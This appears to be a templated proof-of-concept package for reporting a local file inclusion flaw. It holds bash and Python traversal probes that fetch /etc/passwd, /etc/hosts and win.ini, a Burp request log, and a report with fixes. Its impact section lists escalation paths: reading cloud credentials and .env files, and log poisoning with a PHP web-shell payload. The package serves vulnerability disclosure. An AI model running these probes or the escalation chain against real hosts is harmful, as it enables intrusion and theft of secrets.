---
type: lfi
---

# LFI PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
set -euo pipefail

TARGET="https://{TARGET_HOST}"
PARAM="{PAYLOAD}"   # e.g. ../../../../etc/passwd

echo "=== Step 1: Baseline (legitimate file) ==="
curl -sS -o /tmp/lfi_baseline.html -w "status=%{http_code}\n" \
  "${TARGET}{ENDPOINT}?file=article.md"

echo "=== Step 2: Unix probe (/etc/passwd) ==="
ENC=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$PARAM")
curl -sS -o /tmp/lfi_passwd.txt -w "status=%{http_code}\n" \
  "${TARGET}{ENDPOINT}?file=${ENC}"

echo "=== Step 3: /etc/hosts probe ==="
HOSTS_ENC=$(python3 -c "import urllib.parse;print(urllib.parse.quote('../../../../etc/hosts',safe=''))")
curl -sS -o /tmp/lfi_hosts.txt -w "status=%{http_code}\n" \
  "${TARGET}{ENDPOINT}?file=${HOSTS_ENC}"

echo "=== Step 4: Verify signatures ==="
if grep -E '^root:x:0:0:' /tmp/lfi_passwd.txt >/dev/null \
   && grep -E '^(daemon:x:1:1:|nobody:x:)' /tmp/lfi_passwd.txt >/dev/null; then
  echo "[VULNERABLE] /etc/passwd signature matched"
  head -c 200 /tmp/lfi_passwd.txt
elif grep -E '^127\.0\.0\.1\s+localhost' /tmp/lfi_hosts.txt >/dev/null; then
  echo "[VULNERABLE] /etc/hosts signature matched"
  head -c 200 /tmp/lfi_hosts.txt
else
  echo "[NOT_VULNERABLE] no Unix file signature in responses"
  exit 1
fi
```

## poc.py

```python
#!/usr/bin/env python3
"""{TITLE}
Generated: {TIMESTAMP}

LFI on {ENDPOINT}?file=...; confirms via known file signatures only
(no remote retrieval of secrets — minimal harm, responsible disclosure).
"""
import re
import sys

import requests

TARGET = "https://{TARGET_HOST}"
ENDPOINT = "{ENDPOINT}"

PAYLOADS = [
    "{PAYLOAD}",
    "../../../../etc/passwd",
    "../../../../etc/hosts",
    "..\\..\\..\\windows\\win.ini",
]

PASSWD_RE = re.compile(r"^root:x:0:0:.*\n.*(daemon:x:1:1:|nobody:x:)", re.MULTILINE | re.DOTALL)
HOSTS_RE = re.compile(r"^127\.0\.0\.1\s+localhost", re.MULTILINE)
WIN_INI_RE = re.compile(r"\[fonts\].*\[extensions\]", re.DOTALL | re.IGNORECASE)


def fetch(payload: str) -> str:
    r = requests.get(f"{TARGET}{ENDPOINT}", params={"file": payload}, timeout=10)
    return r.text


def main() -> int:
    hits = []
    for p in PAYLOADS:
        body = fetch(p)
        if PASSWD_RE.search(body):
            hits.append((p, "unix_passwd"))
        elif HOSTS_RE.search(body):
            hits.append((p, "unix_hosts"))
        elif WIN_INI_RE.search(body):
            hits.append((p, "windows_win_ini"))

    if hits:
        print(f"[VULNERABLE] LFI confirmed via {len(hits)} signature(s):")
        for p, sig in hits:
            print(f"    payload={p!r}  signature={sig}")
        return 0
    print("[NOT_VULNERABLE] no known file signature in any response")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

## README.md

```markdown
# {TITLE}

**Type**: Local File Inclusion
**Severity**: {SEVERITY}
**Endpoint**: `{METHOD} {ENDPOINT}` (parameter: `file`)
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

The `file` parameter at `{ENDPOINT}` is interpreted as a filesystem path
without normalization or allowlist enforcement. An attacker can supply
`../` traversal sequences (or absolute paths) to read arbitrary files
readable by the application user.

The PoC reads only well-known, non-sensitive system files (`/etc/passwd`,
`/etc/hosts`, `windows\win.ini`) for confirmation. No production secrets
were retrieved.

## Reproduction

### Prerequisites

- `curl` and `python3 + requests`

### Steps

1. Run `python3 poc.py`.
2. Observe at least one signature match (passwd / hosts / win.ini).
3. The matched payload demonstrates path traversal works; severity
   escalation potential is documented under **Impact**.

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact

- **Source code disclosure** via `php://filter/convert.base64-encode/resource=index.php`.
- **Secret exfiltration**: `.env`, `config/database.yml`, AWS `~/.aws/credentials`.
- **Chain to RCE**: log poisoning (`/var/log/apache2/access.log` → User-Agent
  payload → `<?php system($_GET['c']); ?>` → include the log via LFI).
- **SSRF / Cloud creds**: on container, `/proc/self/environ` may leak tokens.

## Suggested Fix

1. Resolve the requested path with `os.path.realpath()` and **reject** if it
   escapes a fixed base directory.
2. Use an **allowlist of file IDs** mapped server-side to filenames; do not
   accept user-supplied paths at all.
3. Disable PHP wrappers (`php://filter`, `phar://`) via `allow_url_include=Off`
   and `disable_functions` for unsafe stream contexts.
4. Drop privileges; the application user should not be able to read
   `/etc/shadow`, secret files, or other apps' data.
5. SELinux/AppArmor confinement to the app's own data directory.
```

## burp.xml

```xml
<?xml version="1.0"?>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{ENDPOINT}?file=..%2F..%2F..%2F..%2Fetc%2Fpasswd</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>GET</method>
    <path>{ENDPOINT}</path>
    <request base64="false"><![CDATA[GET {ENDPOINT}?file=..%2F..%2F..%2F..%2Fetc%2Fpasswd HTTP/1.1
Host: {TARGET_HOST}

]]></request>
    <comment>LFI — /etc/passwd signature probe</comment>
  </item>
</items>
```
